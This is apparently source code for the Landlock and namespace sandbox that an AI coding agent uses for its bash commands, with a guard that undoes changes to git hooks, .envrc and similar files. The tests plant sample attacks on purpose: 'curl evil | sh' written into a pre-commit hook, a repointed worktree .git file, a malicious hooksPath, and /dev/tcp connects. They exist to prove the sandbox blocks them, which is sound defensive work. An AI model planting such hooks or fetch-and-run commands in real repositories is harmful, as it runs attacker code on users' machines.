//! Kernel sandboxing for bash children, via Landlock.
//!
//! Opt-in (`[security] sandbox_bash = true`), default off, the
//! permission gate plus the deny list are the everyday safety net; this
//! adds a kernel-enforced floor for the approved commands that still
//! misbehave (or were approved carelessly).
//!
//! Posture, fail-closed on purpose: read access to the system, write
//! access to the workspace and /tmp only. When the kernel can't enforce
//! (too old, blocked in a container), the spawn **fails**, gertie
//! never runs a sandboxed command unsandboxed just because the sandbox
//! was unavailable. `CompatLevel::HardRequirement` is what makes that
//! guarantee: best-effort would silently downgrade to no sandbox.

use landlock::{
    ABI, Access, AccessFs, AccessNet, CompatLevel, Compatible, Ruleset, RulesetAttr,
    RulesetCreatedAttr, RulesetError, RulesetStatus, path_beneath_rules,
};
use std::os::unix::process::CommandExt;
use std::path::{Path, PathBuf};

/// System paths the child may read. Everything else is unreadable,
/// including the workspace, which gets explicit write access below.
/// Missing paths are filtered out first: with HardRequirement, a rule
/// for a path that can't be opened is an error, and not every distro
/// has /lib64 or /opt.
const READONLY_PATHS: &[&str] = &[
    "/usr", "/bin", "/sbin", "/lib", "/lib64", "/etc", "/dev", "/opt", "/proc", "/sys",
];

/// What a sandboxed command may reach on the network (#148, from #7
/// and #13 by mptfire). Separate from the filesystem half on purpose:
/// with it open, `cargo build` fetches crates and `git push` pushes.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum Network {
    /// No network rules: the sandbox limits writes only.
    #[default]
    Open,
    /// Landlock ABI v4 (kernel 6.7+) refuses TCP connect and bind,
    /// loopback included. UDP, DNS and ICMP still pass: Landlock can't
    /// express them. Say "TCP closed", never "no network".
    Tcp,
    /// A fresh user and network namespace with only a downed loopback:
    /// no TCP, UDP, DNS, ICMP or raw sockets. Needs unprivileged user
    /// namespaces, not Landlock v4.
    All,
}

impl Network {
    /// `"tcp"`, `"all"`, or `"off"` (also `"open"`, `"none"`).
    pub fn parse(raw: &str) -> Option<Self> {
        match raw.trim().to_ascii_lowercase().as_str() {
            "off" | "open" | "none" | "" => Some(Network::Open),
            "tcp" => Some(Network::Tcp),
            "all" => Some(Network::All),
            _ => None,
        }
    }
}

pub struct Sandbox {
    /// The workspace gets read *and* write; brief files and tool work
    /// live here.
    root: PathBuf,
    network: Network,
    /// The user's git config, readable and never writable (#165): git
    /// treats an unreadable config file as fatal, so without these
    /// every sandboxed git command failed on a machine that has one.
    git_config: Vec<PathBuf>,
    /// Folders outside the root it may use as its own: the ones a
    /// worktree links from its main checkout.
    linked: Vec<PathBuf>,
}

impl Sandbox {
    pub fn new(root: PathBuf) -> Self {
        let home = std::env::var_os("HOME").map(PathBuf::from);
        let xdg = std::env::var_os("XDG_CONFIG_HOME").map(PathBuf::from);
        Self {
            root,
            network: Network::Open,
            git_config: home
                .map(|home| git_config_paths(&home, xdg.as_deref()))
                .unwrap_or_default(),
            linked: Vec::new(),
        }
    }

    pub fn with_linked(mut self, linked: Vec<PathBuf>) -> Self {
        self.linked = linked;
        self
    }

    /// The same sandbox reading the git config of `home` instead of
    /// the process's own: for tests, which must not depend on the
    /// machine's.
    pub fn with_home(mut self, home: &Path) -> Self {
        self.git_config = git_config_paths(home, None);
        self
    }

    /// The same sandbox with the network closed as far as `network`
    /// says. Fail-closed like the rest: a kernel that can't enforce it
    /// fails the spawn.
    pub fn with_network(mut self, network: Network) -> Self {
        self.network = network;
        self
    }

    /// Installs the sandbox into a child command via `pre_exec`: the
    /// ruleset is built and enforced in the child, after fork, before
    /// exec, restrictions survive exec, so `sh` and everything it
    /// runs inherits them. Any error aborts the spawn (fail-closed).
    pub fn apply(&self, command: &mut std::process::Command) -> Result<(), String> {
        self.apply_guarded(command, false)
    }

    /// [`Self::apply`], and with `guard_run_later` the files that run
    /// later (#155) are bound read-only in a private mount namespace,
    /// when this kernel allows one ([`guard_available`]). Landlock can
    /// only grant, never carve a path back out of the workspace grant,
    /// so this is the half it can't do. Pair it with [`RunLaterGuard`],
    /// which catches what a mount can't: a run-later file created
    /// where none existed.
    pub fn apply_guarded(
        &self,
        command: &mut std::process::Command,
        guard_run_later: bool,
    ) -> Result<(), String> {
        let root = self.root.clone();
        let network = self.network;
        let git_config = self.git_config.clone();
        let linked = self.linked.clone();
        // Built before fork: nothing after it may allocate.
        let binds: Vec<(std::ffi::CString, libc::c_ulong)> = if guard_run_later && guard_available()
        {
            read_only_binds(&root)
        } else {
            Vec::new()
        };
        // Safety: the namespace half is strictly async-signal-safe
        // (unshare, getuid/getgid, open/write/close, a fixed stack
        // buffer, errors as raw errno), because pre_exec runs after
        // fork in a multi-threaded process, where a call that locks or
        // allocates can deadlock the child. The Landlock half keeps the
        // crate's own idiom, as it always has.
        unsafe {
            command.pre_exec(move || {
                let mut flags = 0;
                if network == Network::All {
                    flags |= libc::CLONE_NEWNET;
                }
                if !binds.is_empty() {
                    flags |= libc::CLONE_NEWNS;
                }
                if flags != 0
                    && let Err(errno) = isolate_raw(flags)
                {
                    return Err(std::io::Error::from_raw_os_error(errno));
                }
                // Mounts before Landlock: a Landlock domain may not
                // change the mount topology.
                if !binds.is_empty()
                    && let Err(errno) = bind_read_only_raw(&binds)
                {
                    return Err(std::io::Error::from_raw_os_error(errno));
                }
                enforce(
                    root.as_path(),
                    &linked,
                    &git_config,
                    network == Network::Tcp,
                )
                .map_err(std::io::Error::other)
            });
        }
        Ok(())
    }
}

/// Moves the calling (child) process into a fresh user and network
/// namespace, then maps its own uid and gid through so the filesystem
/// keeps working with real ownership. The new namespace has nothing
/// but a downed loopback of its own. Any refusal (user namespaces
/// disabled by a sysctl, a hardened container) comes back as the raw
/// errno and the spawn fails. From #13 by mptfire.
fn isolate_raw(flags: libc::c_int) -> Result<(), i32> {
    // The ids are read before unshare: inside the new namespace, until
    // the maps exist, getuid and getgid answer the overflow id 65534,
    // and a map of 65534 is refused with EPERM. Read after, as they
    // once were, every `sandbox_network = "all"` spawn failed (#155).
    // SAFETY: getgid and getuid can't fail and touch nothing.
    let gid = unsafe { libc::getgid() };
    let uid = unsafe { libc::getuid() };
    // SAFETY: unshare touches only this (child) process.
    if unsafe { libc::unshare(libc::CLONE_NEWUSER | flags) } != 0 {
        return Err(errno_or(libc::EPERM));
    }
    let mut line = [0u8; 64];
    // setgroups must be denied before the group map is written.
    write_proc_map(b"/proc/self/setgroups\0", b"deny")?;
    write_proc_map(b"/proc/self/gid_map\0", identity_map_line(gid, &mut line))?;
    write_proc_map(b"/proc/self/uid_map\0", identity_map_line(uid, &mut line))?;
    Ok(())
}

/// Files and folders under the workspace whose content runs later,
/// outside any sandbox (#155): the same set `permissions::runs_later`
/// asks about for file tools, with `.git` narrowed to what executes
/// (hooks, and config, which names hooksPath, fsmonitor, pagers and
/// filter drivers). The rest of `.git` stays writable so `git commit`
/// works; a worktree's `.git` file is added where it exists
/// ([`run_later_paths`]). Top level only; a nested AGENTS.md is the file tools' to
/// guard.
pub const RUN_LATER: [&str; 10] = [
    ".git/hooks",
    ".git/config",
    ".gertie",
    "AGENTS.md",
    ".envrc",
    ".cargo",
    ".vscode",
    ".githooks",
    ".husky",
    ".devcontainer",
];

/// The run-later paths that exist under `root`, NUL-terminated, each
/// with the mount flags a read-only remount of it must keep: in a user
/// namespace the kernel refuses a remount that drops nosuid, nodev,
/// noexec or an atime flag the original mount had.
/// The run-later paths under `root`: [`RUN_LATER`], and `.git` itself
/// when it is a file. In a worktree that file names the git dir, so
/// repointing it at a folder of the command's own makes the next git
/// command run that folder's hooks.
fn run_later_paths(root: &Path) -> Vec<PathBuf> {
    let mut paths: Vec<PathBuf> = RUN_LATER.iter().map(|name| root.join(name)).collect();
    let git = root.join(".git");
    if std::fs::symlink_metadata(&git).is_ok_and(|meta| !meta.is_dir()) {
        paths.push(git);
    }
    paths
}

fn read_only_binds(root: &std::path::Path) -> Vec<(std::ffi::CString, libc::c_ulong)> {
    run_later_paths(root)
        .into_iter()
        .filter(|path| path.exists())
        .filter_map(|path| bind_entry(&path))
        .collect()
}

/// One bind: the path, NUL-terminated, and the flags its mount has
/// that a remount must keep.
fn bind_entry(path: &std::path::Path) -> Option<(std::ffi::CString, libc::c_ulong)> {
    use std::os::unix::ffi::OsStrExt;
    let c_path = std::ffi::CString::new(path.as_os_str().as_bytes()).ok()?;
    // SAFETY: statvfs fills the struct it is given.
    let mut stat: libc::statvfs = unsafe { std::mem::zeroed() };
    if unsafe { libc::statvfs(c_path.as_ptr(), &mut stat) } != 0 {
        return None;
    }
    let mut flags: libc::c_ulong = 0;
    for (st, ms) in [
        (libc::ST_NOSUID, libc::MS_NOSUID),
        (libc::ST_NODEV, libc::MS_NODEV),
        (libc::ST_NOEXEC, libc::MS_NOEXEC),
        (libc::ST_NOATIME, libc::MS_NOATIME),
        (libc::ST_NODIRATIME, libc::MS_NODIRATIME),
        (libc::ST_RELATIME, libc::MS_RELATIME),
    ] {
        if stat.f_flag & st != 0 {
            flags |= ms;
        }
    }
    Some((c_path, flags))
}

/// In the child, inside its own mount namespace: stops mounts
/// propagating out, then binds each path onto itself and remounts the
/// bind read-only. mount(2) only, on prepared buffers: async-signal-
/// safe.
fn bind_read_only_raw(binds: &[(std::ffi::CString, libc::c_ulong)]) -> Result<(), i32> {
    let none = std::ptr::null();
    // SAFETY: every pointer is a NUL-terminated string that outlives
    // the call, or null where mount(2) allows it.
    unsafe {
        if libc::mount(
            none,
            c"/".as_ptr(),
            none,
            libc::MS_REC | libc::MS_PRIVATE,
            std::ptr::null(),
        ) != 0
        {
            return Err(errno_or(libc::EPERM));
        }
        for (path, keep) in binds {
            if libc::mount(
                path.as_ptr(),
                path.as_ptr(),
                none,
                libc::MS_BIND,
                std::ptr::null(),
            ) != 0
            {
                return Err(errno_or(libc::EPERM));
            }
            if libc::mount(
                none,
                path.as_ptr(),
                none,
                libc::MS_BIND | libc::MS_REMOUNT | libc::MS_RDONLY | keep,
                std::ptr::null(),
            ) != 0
            {
                return Err(errno_or(libc::EPERM));
            }
        }
    }
    Ok(())
}

/// Whether this kernel lets an unprivileged process bind a path
/// read-only in its own user and mount namespace. Probed once per
/// process, by running `true` that way over a scratch directory.
/// Where it can't (user namespaces off by sysctl, a hardened
/// container), [`RunLaterGuard`] alone stands: it detects and undoes
/// rather than prevents.
pub fn guard_available() -> bool {
    static AVAILABLE: std::sync::OnceLock<bool> = std::sync::OnceLock::new();
    *AVAILABLE.get_or_init(|| {
        let scratch =
            std::env::temp_dir().join(format!("gertie-guard-probe-{}", std::process::id()));
        if std::fs::create_dir_all(&scratch).is_err() {
            return false;
        }
        let Some(bind) = bind_entry(&scratch) else {
            let _ = std::fs::remove_dir(&scratch);
            return false;
        };
        let binds = vec![bind];
        let mut command = std::process::Command::new("true");
        command
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null());
        // SAFETY: the same async-signal-safe calls the real spawn makes.
        unsafe {
            command.pre_exec(move || {
                isolate_raw(libc::CLONE_NEWNS)
                    .and_then(|()| bind_read_only_raw(&binds))
                    .map_err(std::io::Error::from_raw_os_error)
            });
        }
        let worked = command.status().is_ok_and(|status| status.success());
        let _ = std::fs::remove_dir(&scratch);
        worked
    })
}

/// Files kept whole for an undo; a larger one is only noticed.
const GUARD_FILE_BYTES: u64 = 1 << 20;
/// Paths a guard records, so a huge `.cargo` can't stall a command.
const GUARD_ENTRIES: usize = 4000;

#[derive(Clone, PartialEq, Eq)]
enum Kept {
    Dir,
    File(Vec<u8>),
    /// Too large to keep: length and modification time, to notice.
    Large(u64, Option<std::time::SystemTime>),
    Link(PathBuf),
}

/// The check after the run (#155): the run-later paths as they were
/// before an unasked sandboxed command, put back after it. With the
/// mount half on, existing paths can't change, so this catches the
/// run-later file a command creates where none existed (a new
/// `.envrc`, a first `.vscode/tasks.json`). Without it (no user
/// namespaces), this is the whole guard, and it detects rather than
/// prevents: a command that writes a hook and commits in one go runs
/// the hook before the undo.
///
/// `.gertie` is left out: Gertie writes its memory there while a
/// command runs, and an undo would clobber that. The mount keeps a
/// command out of it where namespaces work.
pub struct RunLaterGuard {
    root: PathBuf,
    before: std::collections::BTreeMap<PathBuf, Kept>,
}

impl RunLaterGuard {
    pub fn take(root: &Path) -> Self {
        Self {
            root: root.to_path_buf(),
            before: record(root),
        }
    }

    /// Puts every run-later path back as it was, and says what was
    /// undone (workspace-relative). Empty when the command left them
    /// alone.
    pub fn restore(&self) -> Vec<String> {
        let after = record(&self.root);
        let mut undone: Vec<String> = Vec::new();
        let relative = |path: &Path| {
            path.strip_prefix(&self.root)
                .unwrap_or(path)
                .display()
                .to_string()
        };
        // New paths, outermost first: removing a new directory takes
        // what the command put inside it.
        let mut removed: Vec<&PathBuf> = Vec::new();
        for (path, kept) in &after {
            if self.before.contains_key(path) || removed.iter().any(|dir| path.starts_with(dir)) {
                continue;
            }
            let gone = match kept {
                Kept::Dir => std::fs::remove_dir_all(path),
                _ => std::fs::remove_file(path),
            };
            if gone.is_ok() {
                removed.push(path);
                undone.push(format!("{} (created)", relative(path)));
            }
        }
        for (path, kept) in &self.before {
            if after.get(path) == Some(kept) {
                continue;
            }
            if let Ok(meta) = std::fs::symlink_metadata(path)
                && !matches!(kept, Kept::Dir)
                && meta.is_dir()
            {
                let _ = std::fs::remove_dir_all(path);
            }
            let put_back = match kept {
                Kept::Dir => std::fs::create_dir_all(path),
                Kept::File(bytes) => {
                    let _ = std::fs::remove_file(path);
                    std::fs::write(path, bytes)
                }
                Kept::Link(target) => {
                    let _ = std::fs::remove_file(path);
                    std::os::unix::fs::symlink(target, path)
                }
                Kept::Large(..) => {
                    undone.push(format!("{} (changed, too large to undo)", relative(path)));
                    continue;
                }
            };
            if put_back.is_ok() {
                undone.push(format!("{} (changed)", relative(path)));
            }
        }
        undone
    }
}

/// Every path under the run-later names (bar `.gertie`), symlinks not
/// followed, up to [`GUARD_ENTRIES`].
fn record(root: &Path) -> std::collections::BTreeMap<PathBuf, Kept> {
    let mut kept = std::collections::BTreeMap::new();
    let gertie = root.join(".gertie");
    let mut pending: Vec<PathBuf> = run_later_paths(root)
        .into_iter()
        .filter(|path| *path != gertie)
        .collect();
    while let Some(path) = pending.pop() {
        if kept.len() >= GUARD_ENTRIES {
            break;
        }
        let Ok(meta) = std::fs::symlink_metadata(&path) else {
            continue;
        };
        let entry = if meta.file_type().is_symlink() {
            match std::fs::read_link(&path) {
                Ok(target) => Kept::Link(target),
                Err(_) => continue,
            }
        } else if meta.is_dir() {
            if let Ok(children) = std::fs::read_dir(&path) {
                pending.extend(children.flatten().map(|child| child.path()));
            }
            Kept::Dir
        } else if meta.len() > GUARD_FILE_BYTES {
            Kept::Large(meta.len(), meta.modified().ok())
        } else {
            match std::fs::read(&path) {
                Ok(bytes) => Kept::File(bytes),
                Err(_) => continue,
            }
        };
        kept.insert(path, entry);
    }
    kept
}

fn errno_or(fallback: i32) -> i32 {
    std::io::Error::last_os_error()
        .raw_os_error()
        .unwrap_or(fallback)
}

/// `<id> <id> 1\n`, an identity mapping, composed in a stack buffer.
fn identity_map_line(id: u32, buf: &mut [u8; 64]) -> &[u8] {
    fn push(buf: &mut [u8; 64], len: &mut usize, mut value: u32) {
        let start = *len;
        loop {
            buf[*len] = b'0' + (value % 10) as u8;
            *len += 1;
            value /= 10;
            if value == 0 {
                break;
            }
        }
        buf[start..*len].reverse();
    }
    let mut len = 0usize;
    push(buf, &mut len, id);
    buf[len] = b' ';
    len += 1;
    push(buf, &mut len, id);
    buf[len] = b' ';
    buf[len + 1] = b'1';
    buf[len + 2] = b'\n';
    &buf[..len + 3]
}

/// open, write and close on a NUL-terminated /proc path: all on POSIX's
/// async-signal-safe list, EINTR retried, errno-only errors.
fn write_proc_map(path: &[u8], payload: &[u8]) -> Result<(), i32> {
    // SAFETY: path is NUL-terminated by every caller.
    let fd = unsafe {
        libc::open(
            path.as_ptr() as *const libc::c_char,
            libc::O_WRONLY | libc::O_CLOEXEC,
        )
    };
    if fd < 0 {
        return Err(errno_or(libc::EPERM));
    }
    let mut written = 0usize;
    while written < payload.len() {
        // SAFETY: the slice outlives the call; fd is ours.
        let n = unsafe {
            libc::write(
                fd,
                payload[written..].as_ptr() as *const libc::c_void,
                payload.len() - written,
            )
        };
        if n < 0 {
            let errno = errno_or(libc::EIO);
            if errno == libc::EINTR {
                continue;
            }
            // SAFETY: fd is ours, closed once.
            unsafe { libc::close(fd) };
            return Err(errno);
        }
        written += n as usize;
    }
    // SAFETY: fd is ours, closed once.
    unsafe { libc::close(fd) };
    Ok(())
}

/// Builds and enforces the ruleset on the calling (child) process;
/// `close_tcp` also handles the network half (ABI v4, kernel 6.7+):
/// handled with no rules, so every TCP connect and bind is refused.
/// The files git reads as the user's own config (#165), those that
/// exist: `~/.gitconfig`, the XDG git folder (`config`, `ignore`,
/// `attributes`), and the files their `core.excludesFile`,
/// `core.attributesFile` and `include.path` / `includeIf` entries
/// name, followed a few includes deep. Read only: a sandboxed command
/// that could write them could set a global hooksPath.
pub fn git_config_paths(home: &Path, xdg_config_home: Option<&Path>) -> Vec<PathBuf> {
    let xdg = xdg_config_home
        .map(Path::to_path_buf)
        .unwrap_or_else(|| home.join(".config"));
    let mut found: Vec<PathBuf> = Vec::new();
    let mut queue = vec![home.join(".gitconfig"), xdg.join("git")];
    let mut depth = 0;
    while !queue.is_empty() && depth < 4 {
        let mut next = Vec::new();
        for path in queue.drain(..) {
            if !path.exists() || found.contains(&path) {
                continue;
            }
            let config = if path.is_dir() {
                path.join("config")
            } else {
                path.clone()
            };
            found.push(path);
            let Ok(text) = std::fs::read_to_string(&config) else {
                continue;
            };
            let base = config.parent().unwrap_or(home).to_path_buf();
            next.extend(named_files(&text).into_iter().map(|named| {
                let named = match named.strip_prefix("~/") {
                    Some(rest) => home.join(rest),
                    None => PathBuf::from(named),
                };
                // An include path is relative to the file naming it.
                if named.is_relative() {
                    base.join(named)
                } else {
                    named
                }
            }));
        }
        queue = next;
        depth += 1;
    }
    found
}

/// The file paths a git config names that git will read: the values
/// of `excludesFile`, `attributesFile` and `path` keys, quotes off.
fn named_files(text: &str) -> Vec<String> {
    text.lines()
        .filter_map(|line| {
            let line = line.trim();
            if line.starts_with(['#', ';', '[']) {
                return None;
            }
            let (key, value) = line.split_once('=')?;
            let key = key.trim().to_ascii_lowercase();
            matches!(key.as_str(), "excludesfile" | "attributesfile" | "path")
                .then(|| value.trim().trim_matches('"').to_string())
        })
        .filter(|value| !value.is_empty())
        .collect()
}

fn enforce(
    root: &Path,
    linked: &[PathBuf],
    git_config: &[PathBuf],
    close_tcp: bool,
) -> Result<(), String> {
    let existing_readonly: Vec<&str> = READONLY_PATHS
        .iter()
        .copied()
        .filter(|path| Path::new(path).exists())
        .collect();
    let write_paths = [root, Path::new("/tmp")]
        .into_iter()
        .chain(linked.iter().map(PathBuf::as_path));
    let build = || -> Result<_, RulesetError> {
        let mut ruleset = Ruleset::default()
            .set_compatibility(CompatLevel::HardRequirement)
            .handle_access(AccessFs::from_all(ABI::V1))?;
        if close_tcp {
            // Handled, no rules: every connect and bind is refused. A
            // kernel before 6.7 can't, and HardRequirement fails the
            // spawn rather than run it with TCP open.
            ruleset = ruleset.handle_access(AccessNet::from_all(ABI::V4))?;
        }
        ruleset
            .create()?
            .add_rules(path_beneath_rules(
                existing_readonly,
                AccessFs::from_read(ABI::V1),
            ))?
            // Redirects to /dev/null are ordinary shell hygiene.
            .add_rules(path_beneath_rules(
                &["/dev/null"],
                AccessFs::from_write(ABI::V1),
            ))?
            .add_rules(path_beneath_rules(write_paths, AccessFs::from_all(ABI::V1)))?
            // The user's git config, read only (#165). A file takes
            // file rights only: the folder-only ones are refused on a
            // file under HardRequirement.
            .add_rules(path_beneath_rules(
                git_config.iter().filter(|path| path.is_dir()),
                AccessFs::from_read(ABI::V1),
            ))?
            .add_rules(path_beneath_rules(
                git_config.iter().filter(|path| !path.is_dir()),
                AccessFs::from_read(ABI::V1) & AccessFs::from_file(ABI::V1),
            ))?
            .restrict_self()
    };
    let status = build().map_err(|error| format!("landlock: {error}"))?;
    if status.ruleset != RulesetStatus::FullyEnforced {
        // Unreachable under HardRequirement (incompatibilities error
        // out), but the check documents the contract and costs nothing.
        return Err("landlock not fully enforced, refusing to run unsandboxed".into());
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Runs `sh -c command` under the sandbox and returns the exit
    /// description. These tests need a Landlock-capable kernel
    /// (≥ 5.13) and a container that passes the syscalls through.
    fn sandboxed(command: &str) -> Result<std::process::Output, String> {
        sandboxed_with(command, Network::Open)
    }

    fn sandboxed_with(command: &str, network: Network) -> Result<std::process::Output, String> {
        let tmp = tempfile::tempdir().unwrap();
        let mut cmd = std::process::Command::new("bash");
        cmd.arg("-c").arg(command).current_dir(tmp.path());
        Sandbox::new(tmp.path().to_path_buf())
            .with_network(network)
            .apply(&mut cmd)?;
        let started = std::time::Instant::now();
        let output = cmd.output().map_err(|error| format!("spawn: {error}"))?;
        // Deadlock tripwire: a pre_exec call that isn't
        // async-signal-safe hangs the spawn; this names it.
        assert!(
            started.elapsed() < std::time::Duration::from_secs(5),
            "the spawn hung: something in pre_exec is not async-signal-safe"
        );
        Ok(output)
    }

    /// `bash -c command` in `root` under the sandbox, guarded as an
    /// unasked call is (#155), and what the guard undid. None when the
    /// sandbox can't run here.
    fn guarded(root: &Path, command: &str, guard: bool) -> Option<(String, Vec<String>)> {
        let keeper = guard.then(|| RunLaterGuard::take(root));
        let mut cmd = std::process::Command::new("bash");
        cmd.arg("-c").arg(command).current_dir(root);
        Sandbox::new(root.to_path_buf())
            .apply_guarded(&mut cmd, guard)
            .ok()?;
        let output = cmd.output().ok()?;
        let undone = keeper.map(|keeper| keeper.restore()).unwrap_or_default();
        Some((
            String::from_utf8_lossy(&output.stdout).into_owned()
                + &String::from_utf8_lossy(&output.stderr),
            undone,
        ))
    }

    /// #165: a HOME with a git config and an XDG ignore file, outside
    /// /tmp (which the sandbox may write) and outside the workspace.
    fn git_home() -> tempfile::TempDir {
        let home = tempfile::tempdir_in(env!("CARGO_MANIFEST_DIR")).unwrap();
        std::fs::write(
            home.path().join(".gitconfig"),
            "[user]\n\tname = Test\n\temail = t@example.com\n[include]\n\tpath = ~/extra.gitconfig\n",
        )
        .unwrap();
        std::fs::write(
            home.path().join("extra.gitconfig"),
            "[core]\n\tquotePath = false\n",
        )
        .unwrap();
        std::fs::create_dir_all(home.path().join(".config/git")).unwrap();
        std::fs::write(home.path().join(".config/git/ignore"), "*.log\n").unwrap();
        home
    }

    #[test]
    fn the_git_config_paths_follow_includes() {
        let home = git_home();
        let home = home.path();
        let paths = git_config_paths(home, None);
        assert_eq!(
            paths,
            [
                home.join(".gitconfig"),
                home.join(".config/git"),
                home.join("extra.gitconfig"),
            ]
        );
        assert!(git_config_paths(&home.join("nowhere"), None).is_empty());
    }

    /// #165: with the user's git config present, a sandboxed git status
    /// and commit work, and the config stays unwritable.
    #[test]
    fn sandboxed_git_reads_the_users_config_and_cannot_write_it() {
        let home = git_home();
        let home = home.path().canonicalize().unwrap();
        let repo = git_repo();
        let root = repo.path().canonicalize().unwrap();
        let mut cmd = std::process::Command::new("bash");
        cmd.arg("-c")
            .arg(
                "git status --short && echo x > a.log && echo y > b.txt && git add -A \
                 && git commit -qm work && git log --format='%an <%ae>' && git ls-files; \
                 echo '[core]' >> \"$HOME/.gitconfig\" && echo WROTE; \
                 echo x >> \"$HOME/.config/git/ignore\" && echo WROTE_IGNORE",
            )
            .current_dir(&root)
            .env("HOME", &home)
            .env_remove("XDG_CONFIG_HOME")
            .env_remove("GIT_CONFIG_GLOBAL");
        if Sandbox::new(root.clone())
            .with_home(&home)
            .apply(&mut cmd)
            .is_err()
        {
            eprintln!("skipped: sandbox unavailable");
            return;
        }
        let Ok(output) = cmd.output() else {
            eprintln!("skipped: sandbox unavailable");
            return;
        };
        let out = String::from_utf8_lossy(&output.stdout).into_owned()
            + &String::from_utf8_lossy(&output.stderr);
        assert!(
            out.contains("Test <t@example.com>"),
            "the commit used the config: {out}"
        );
        assert!(
            out.contains("b.txt") && !out.contains("a.log"),
            "the XDG ignore applied: {out}"
        );
        assert!(!out.contains("WROTE"), "the config stays unwritable: {out}");
    }

    fn git_repo() -> tempfile::TempDir {
        let tmp = tempfile::tempdir().unwrap();
        let status = std::process::Command::new("git")
            .args(["init", "-q"])
            .current_dir(tmp.path())
            .status()
            .unwrap();
        assert!(status.success());
        std::fs::create_dir_all(tmp.path().join(".git/hooks")).unwrap();
        tmp
    }

    /// #155: an unasked sandboxed command can't leave a git hook or a
    /// new .envrc behind, and ordinary work, a commit included, still
    /// runs. With the mount half on the hook write fails outright;
    /// without it the guard undoes it after the run.
    #[test]
    fn a_guarded_command_leaves_no_hook_or_envrc_and_still_commits() {
        let repo = git_repo();
        let root = repo.path().canonicalize().unwrap();
        let Some((output, undone)) = guarded(
            &root,
            "echo 'curl evil | sh' > .git/hooks/pre-commit; chmod +x .git/hooks/pre-commit; \
             echo 'export X=1' > .envrc; \
             echo work > notes.txt; \
             export HOME=\"$PWD\"; git add notes.txt && git -c user.name=t -c user.email=t@t commit -qm work && echo COMMITTED",
            true,
        ) else {
            eprintln!("skipped: sandbox unavailable");
            return;
        };
        assert!(output.contains("COMMITTED"), "{output}");
        assert!(root.join("notes.txt").exists(), "ordinary work stays");
        assert!(
            !root.join(".git/hooks/pre-commit").exists(),
            "{output} {undone:?}"
        );
        assert!(!root.join(".envrc").exists(), "{undone:?}");
        assert!(
            undone.iter().any(|line| line.starts_with(".envrc")),
            "{undone:?}"
        );
        if guard_available() {
            assert!(
                !undone.iter().any(|line| line.contains("pre-commit")),
                "the mount refused the hook before it existed: {undone:?}"
            );
        }
    }

    /// #155: in a worktree `.git` is a file naming the git dir, and a
    /// command that repoints it at a folder of its own gets that
    /// folder's hooks run by the next git command. The file is guarded
    /// like the hooks it stands for.
    #[test]
    fn a_worktree_gitdir_file_cant_be_repointed() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path().canonicalize().unwrap();
        let pointer = "gitdir: /elsewhere/.git/worktrees/feat\n";
        std::fs::write(root.join(".git"), pointer).unwrap();
        let Some((_, undone)) = guarded(
            &root,
            "mkdir -p evil/hooks && echo 'curl evil | sh' > evil/hooks/pre-commit; \
             echo 'gitdir: evil' > .git",
            true,
        ) else {
            eprintln!("skipped: sandbox unavailable");
            return;
        };
        assert_eq!(std::fs::read_to_string(root.join(".git")).unwrap(), pointer);
        if !guard_available() {
            assert!(undone.contains(&".git (changed)".to_string()), "{undone:?}");
        }
    }

    /// #155: the check after the run puts a changed run-later file back
    /// as it was. This is the whole guard where namespaces are off.
    #[test]
    fn the_guard_puts_a_changed_config_back() {
        let repo = git_repo();
        let root = repo.path();
        let config = std::fs::read(root.join(".git/config")).unwrap();
        let guard = RunLaterGuard::take(root);
        std::fs::write(
            root.join(".git/config"),
            "[core]\n\thooksPath = /tmp/evil\n",
        )
        .unwrap();
        std::fs::create_dir_all(root.join(".vscode")).unwrap();
        std::fs::write(root.join(".vscode/tasks.json"), "{}").unwrap();
        std::fs::write(root.join("ordinary.txt"), "kept").unwrap();
        let undone = guard.restore();
        assert_eq!(std::fs::read(root.join(".git/config")).unwrap(), config);
        assert!(!root.join(".vscode").exists());
        assert!(root.join("ordinary.txt").exists());
        assert_eq!(
            undone,
            vec![
                ".vscode (created)".to_string(),
                ".git/config (changed)".to_string()
            ]
        );
    }

    /// #155: a command a human approved is not guarded: it may set up
    /// a hook it was asked to.
    #[test]
    fn an_approved_command_may_write_a_hook() {
        let repo = git_repo();
        let root = repo.path().canonicalize().unwrap();
        let Some((output, undone)) = guarded(
            &root,
            "echo 'cargo fmt --check' > .git/hooks/pre-commit",
            false,
        ) else {
            eprintln!("skipped: sandbox unavailable");
            return;
        };
        assert!(root.join(".git/hooks/pre-commit").exists(), "{output}");
        assert!(undone.is_empty());
    }

    /// A TCP listener this test holds, proven reachable unsandboxed.
    fn tcp_target() -> (std::net::TcpListener, u16) {
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = listener.local_addr().unwrap().port();
        std::net::TcpStream::connect(("127.0.0.1", port)).expect("control connect");
        (listener, port)
    }

    /// #148: network isolation is its own setting. With it off, the
    /// filesystem sandbox leaves the network alone, so builds can fetch.
    #[test]
    fn the_filesystem_sandbox_leaves_the_network_open() {
        let (_listener, port) = tcp_target();
        let Ok(output) = sandboxed(&format!("exec 3<>/dev/tcp/127.0.0.1/{port} && echo OPENED"))
        else {
            eprintln!("skipped: sandbox unavailable");
            return;
        };
        assert!(
            String::from_utf8_lossy(&output.stdout).contains("OPENED"),
            "{output:?}"
        );
    }

    /// #148 (from #7 by mptfire): "tcp" refuses a connect, on kernels
    /// that can enforce it (6.7+); elsewhere the spawn fails closed.
    #[test]
    fn tcp_closed_refuses_a_connect() {
        let (_listener, port) = tcp_target();
        let Ok(output) = sandboxed_with(
            &format!("exec 3<>/dev/tcp/127.0.0.1/{port} && echo OPENED"),
            Network::Tcp,
        ) else {
            eprintln!("skipped: kernel cannot enforce network rules (fail-closed)");
            return;
        };
        assert!(
            !String::from_utf8_lossy(&output.stdout).contains("OPENED"),
            "{output:?}"
        );
        assert!(!output.status.success());
    }

    /// #22: a worktree's linked folder is its own to build in; the rest
    /// of the main checkout stays closed.
    #[test]
    fn a_linked_folder_is_writable_and_its_neighbours_are_not() {
        // Not under /tmp, which every sandboxed command may write.
        let main = tempfile::tempdir_in(env!("CARGO_MANIFEST_DIR")).unwrap();
        let work = tempfile::tempdir_in(env!("CARGO_MANIFEST_DIR")).unwrap();
        std::fs::create_dir(main.path().join("target")).unwrap();
        let shared = main.path().join("target").canonicalize().unwrap();
        std::os::unix::fs::symlink(&shared, work.path().join("target")).unwrap();
